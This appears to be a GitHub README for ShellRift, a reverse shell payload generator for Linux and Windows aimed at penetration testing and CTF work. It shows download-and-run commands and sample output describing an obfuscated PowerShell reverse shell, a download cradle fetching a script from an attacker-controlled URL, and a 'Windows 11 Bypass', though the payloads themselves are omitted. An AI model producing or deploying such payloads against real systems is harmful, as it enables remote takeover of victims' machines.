# ShellRift
A cross‑platform reverse shell payload generator for Linux and Windows – built for authorized penetration testing and CTF.


## ShellRift-linux.sh
Auto Assign your tun0 Interface Ip Address and Default Port 9001
```bash
wget https://raw.githubusercontent.com/0xmrsecurity/ShellRift/refs/heads/main/ShellRift-linux.sh
chmod +x ShellRift-linux.sh
bash ./ShellRift-linux.sh --help

bash ./ShellRift-linux.sh
[+] No --lhost provided, detecting tun0 IP...
[+] tun0 IP: x.x.x.x
[+] Linux Reverse Shell Payloads (LHOST=x.x.x.x, LPORT=9001)

<Sniped all>
```

## ShellRift-Window.sh
```bash
wget https://raw.githubusercontent.com/0xmrsecurity/ShellRift/refs/heads/main/ShellRift-Window.sh
chmod +x ShellRift-Window.sh
bash ./ShellRift-Window.sh --help

bash ./ShellRift-Window.sh --lhost x.x.x.x --lport 9001 --sport 8000 
[*] Configuration:
    Listener IP:   x.x.x.x
    Listener Port: 9001
    Server Port:   8000
    Server URL:    http://x.x.x.x:8000/touch.ps1

[+] Generating random variable names...
[+] Creating PowerShell reverse shell...
[+] Creating download cradle...
[+] Encoding payload...
[+] Saving payloads to payload.txt...

<sniped all>
```

# Windows 11 Bypass

### victim view

<img width="1200" height="1010" alt="home-screen" src="https://github.com/user-attachments/assets/01279012-889e-48de-b380-5f8f2efd7167" />


### Attacker Terminal

<img width="1200" height="791" alt="kali-screen" src="https://github.com/user-attachments/assets/dcc03897-84cc-47db-8d99-c639b0ec046b" />

